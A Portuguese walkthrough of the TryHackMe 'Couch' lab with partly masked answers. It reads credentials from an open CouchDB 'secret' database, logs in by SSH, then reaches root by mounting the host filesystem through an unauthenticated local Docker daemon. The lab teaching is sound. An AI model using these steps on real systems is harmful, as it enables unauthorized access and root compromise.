# Couch

- Sala: [TryHackMe — Couch](https://tryhackme.com/room/couch)
- Categoria: exploração web e sistemas
- Técnicas: banco documental exposto, credenciais em JSON, SSH e API Docker local.

## Enumeração

Inicie somente a Lab Machine e use a Kali local conectada à VPN. Varra todas as portas TCP, pois a porta do banco pode ficar fora do conjunto padrão do Nmap:

```sh
nmap -sV -p- <IP>
curl -s http://<IP>:5984/
curl -s 'http://<IP>:5984/<ROTA_DE_LISTAGEM>'
```

### Pergunta 1 - Quantas portas abertas?

Conte apenas as linhas `open` da varredura completa `-p-`. O banco usa uma porta fora das mais comuns, por isso confira a lista inteira antes de responder.

Resposta: `...`

### Pergunta 2 - Sistema de banco de dados?

Leia o JSON de `curl -s http://<IP>:5984/`. O campo que descreve o produto identifica o sistema do banco.

Resposta: `Cou...`

### Pergunta 3 - Porta do banco de dados?

Na saída Nmap, localize a linha do serviço identificado pelo JSON e copie o número antes de `/tcp`.

Resposta: `5...`

### Pergunta 4 - Versão do banco de dados?

No JSON da raiz da API, leia o campo `version`. Copie a cadeia completa exibida pela instância.

Resposta: `1.6...`

### Pergunta 5 - Caminho da ferramenta web de administração?

Consulte a documentação da versão identificada e teste no navegador o endpoint da interface administrativa. Registre apenas o caminho relativo confirmado pela página.

Resposta: `_ut...`

### Pergunta 6 - Caminho para listar os bancos?

Na mesma documentação, localize o endpoint de listagem e valide com `curl -s http://<IP>:5984/<ROTA_DE_LISTAGEM>`. A saída deve enumerar os bancos, incluindo o de nome sugestivo.

Resposta: `_al...`

A resposta da raiz da API identifica o produto e a versão. Consulte a documentação dessa versão e enumere os endpoints de administração e listagem de bancos; seus caminhos são perguntas da sala. Depois, inspecione o banco de dados com nome sugestivo e inclua os documentos na resposta:

```sh
curl -s 'http://<IP>:5984/secret/_all_docs?include_docs=true'
```

O documento contém uma propriedade `passwordbackup` no formato `usuário:senha`. Use essas credenciais apenas na máquina da sala.

### Pergunta 7 - Credenciais encontradas?

Leia `passwordbackup` no documento retornado por `secret/_all_docs?include_docs=true`. Copie o par `usuário:senha` e confirme-o com login SSH na Lab Machine.

Resposta: `ate...`

## Acesso e escalada

Entre por SSH com a conta encontrada e leia `~/user.txt`. A enumeração local e o histórico de comandos mostram Docker com daemon TCP em `127.0.0.1:2375`. Esse endpoint local responde sem autenticação. Confira a versão e as imagens disponíveis:

### Pergunta 8 - user.txt

Após o login SSH, confirme a identidade com `whoami` e execute `cat ~/user.txt`. Copie a flag inteira.

Resposta: `THM{1ns...}`

```sh
curl -s http://127.0.0.1:2375/version
docker -H 127.0.0.1:2375 images
```

Se a imagem `alpine` estiver presente, monte a raiz do host somente para leitura em um contêiner temporário e leia a prova de root:

```sh
docker -H 127.0.0.1:2375 run --rm -v /:/mnt:ro alpine cat /mnt/root/root.txt
```

O daemon Docker executa com privilégios de root e faz a montagem do sistema do host, apesar de o usuário SSH não pertencer ao grupo `docker`. `--rm` remove o contêiner após a leitura. Confirme as respostas na sala e encerre a Lab Machine.

### Pergunta 9 - root.txt

Confirme que a montagem somente leitura retornou `/mnt/root/root.txt` do host, e não um arquivo do contêiner. O conteúdo emitido pelo comando Docker é a resposta final.

Resposta: `THM{RCE...}`

## Referência

- [Relato sobre o banco e Docker na sala Couch](https://doce.sh/blog/tryhackme-couch)

## Arquivos auxiliares

Este guia não requer arquivos auxiliares; os comandos estão no próprio texto.
